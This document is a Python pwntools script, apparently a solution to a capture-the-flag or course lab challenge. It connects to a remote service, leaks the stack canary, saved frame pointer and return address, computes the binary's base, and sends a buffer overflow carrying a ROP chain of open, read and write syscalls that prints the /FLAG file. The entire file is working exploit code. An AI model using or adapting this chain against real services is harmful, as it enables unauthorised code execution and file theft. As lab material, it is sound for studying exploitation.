from pwn import *

HOST = "up.zoolab.org"
PORT = 12344

io = remote(HOST, PORT)

# buf1 在 -0xc0，canary 在 -0x8
# canary 只有 7 byte，不能只打 0xb8
io.recvuntil(b"What's your name? ")
io.send(b'A' * 0xb9)
io.recvuntil(b"Welcome, ")

received_data = io.recvuntil(b"\nWhat's the room number? ", drop=True)
leaked_canary_bytes = received_data[0xb9 : 0xb9 + 7]
leaked_canary_bytes = b'\x00' + leaked_canary_bytes
leaked_canary = u64(leaked_canary_bytes)

# buf2 在 -0x90，sfp (pushed rbp) 在 0x0
io.send(b'B' * 0x90)
io.recvuntil(b"The room number is: ")
received_data = io.recvuntil(b"\nWhat's the customer's name? ", drop=True)
leaked_sfp_bytes = received_data[0x90 : 0x90+8]
if len(leaked_sfp_bytes) < 8:
    leaked_sfp_bytes += b'\x00' * (8 - len(leaked_sfp_bytes))
leaked_sfp = u64(leaked_sfp_bytes)
# 有時候會是 0，錯誤
print(f"Leaked SFP: {hex(leaked_sfp)}")

# buf3 在 -0x60，return address 在 +0x8
io.send(b'C' * 0x68)
io.recvuntil(b"The customer's name is: ")
received_data = io.recvuntil(b"\nLeave your message: ", drop=True)
leaked_rip_bytes = received_data[0x68 :]
if len(leaked_rip_bytes) < 8:
    leaked_rip_bytes += b'\x00' * (8 - len(leaked_rip_bytes))
leaked_rip = u64(leaked_rip_bytes)
binary_base = leaked_rip - 0x9c83

pop_rdi_ret = binary_base + 0xbc33
pop_rsi_ret = binary_base + 0xa7a8
pop_rdx_ret = binary_base + 0x15f6e
pop_rax_ret = binary_base + 0x66287
push_rax_ret = binary_base + 0x697d1
syscall_ret = binary_base + 0x30ba6

# magic number (-8)
addr_flag_string_on_stack = leaked_sfp - 8 + 256
addr_read_buffer_on_stack = addr_flag_string_on_stack + 8

rop_list = []
# open
rop_list.extend([pop_rdi_ret, addr_flag_string_on_stack])
rop_list.extend([pop_rsi_ret, 0])
rop_list.extend([pop_rdx_ret, 0])
rop_list.extend([pop_rax_ret, 2])
rop_list.append(syscall_ret)
# magic number fd = 3
rop_list.extend([pop_rdi_ret, 3])
rop_list.extend([pop_rsi_ret, addr_read_buffer_on_stack])
rop_list.extend([pop_rdx_ret, 0x60])
rop_list.extend([pop_rax_ret, 0])
rop_list.append(syscall_ret)
# write 測試得到 flag 長度 53
rop_list.extend([pop_rax_ret, 1])
rop_list.extend([pop_rdi_ret, 1])
rop_list.extend([pop_rsi_ret, addr_read_buffer_on_stack])
rop_list.extend([pop_rdx_ret, 53])
rop_list.append(syscall_ret)
# exit
rop_list.extend([pop_rdi_ret, 0])
rop_list.extend([pop_rax_ret, 60])
rop_list.append(syscall_ret)

chain = b"".join(p64(e) for e in rop_list)

rop_data = b"/FLAG\0\0\0"

# msg + canary + sfp(8)
overflow_payload = b'D' * 0x28
overflow_payload += p64(leaked_canary)
overflow_payload += p64(leaked_sfp)
overflow_payload += chain
overflow_payload += rop_data
io.send(overflow_payload)

io.recvuntil(b"Thank you!\n\n")
flag = io.recvall(timeout=5)
print("FLAG:", flag.decode(errors='ignore'))

io.close()